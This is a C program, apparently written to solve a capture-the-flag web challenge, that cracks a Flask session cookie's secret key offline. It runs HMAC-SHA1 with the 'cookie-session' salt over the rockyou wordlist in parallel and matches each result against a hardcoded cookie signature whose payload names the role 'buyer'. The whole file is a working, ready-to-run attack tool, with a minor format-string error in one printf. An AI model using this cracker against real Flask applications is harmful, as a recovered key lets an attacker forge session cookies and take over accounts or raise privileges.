#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <openssl/hmac.h>
#include <openssl/evp.h>
#include <omp.h>
#include <zlib.h>

static const char b64_table[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

void b64url_encode(const unsigned char *in, int len, char *out) {
    int i = 0, j = 0;
    while (i < len) {
        unsigned int a = i < len ? in[i++] : 0;
        unsigned int b = i < len ? in[i++] : 0;
        unsigned int c = i < len ? in[i++] : 0;

        unsigned int triple = (a << 16) + (b << 8) + c;

        out[j++] = b64_table[(triple >> 18) & 0x3F];
        out[j++] = b64_table[(triple >> 12) & 0x3F];
        if (j >= 27) break; // target sig is 27 chars
        out[j++] = b64_table[(triple >> 6) & 0x3F];
        if (j >= 27) break;
        out[j++] = b64_table[triple & 0x3F];
    }
    out[27] = '\0';
}

int main() {
    const char *target_sig = "b3yzo3Fe3YV5J39yQ9I_4XBXlgE";
    const char *msg = "eyJyb2xlIjoiYnV5ZXIiLCJ1c2VyIjoiYl92ZG10d3AifQ.apkwIw";
    size_t msg_len = strlen(msg);

    gzFile gz = gzopen("/usr/share/wordlists/rockyou.txt.gz", "rb");
    if (!gz) {
        printf("Error opening wordlist\n");
        return 1;
    }

    printf("[*] Reading rockyou.txt.gz into memory...\n");
    size_t cap = 15000000;
    char **words = malloc(cap * sizeof(char*));
    size_t count = 0;

    char line[512];
    while (gzgets(gz, line, sizeof(line))) {
        size_t len = strlen(line);
        while (len > 0 && (line[len-1] == '\n' || line[len-1] == '\r')) {
            line[--len] = '\0';
        }
        words[count] = strdup(line);
        count++;
        if (count >= cap) break;
    }
    gzclose(gz);
    printf("[*] Loaded %len words. Cracking using OpenMP...\n", count);

    int found = 0;
    char secret[512] = {0};

    #pragma omp parallel for schedule(dynamic, 10000)
    for (size_t i = 0; i < count; i++) {
        if (found) continue;

        unsigned char derived_key[20];
        unsigned int derived_len = 0;
        HMAC(EVP_sha1(), "cookie-session", 14, (unsigned char*)words[i], strlen(words[i]), derived_key, &derived_len);

        unsigned char mac[20];
        unsigned int mac_len = 0;
        HMAC(EVP_sha1(), derived_key, 20, (unsigned char*)msg, msg_len, mac, &mac_len);

        char sig[32];
        b64url_encode(mac, 20, sig);

        if (strncmp(sig, target_sig, 27) == 0) {
            #pragma omp critical
            {
                found = 1;
                strcpy(secret, words[i]);
            }
        }
    }

    if (found) {
        printf("\n[+] SUCCESS! FLASK SECRET KEY: '%s'\n", secret);
        FILE *f = fopen("Test/Web/NOSJ/secret_key.txt", "w");
        if (f) {
            fputs(secret, f);
            fclose(f);
        }
    } else {
        printf("[-] Key not found in wordlist.\n");
    }

    return 0;
}
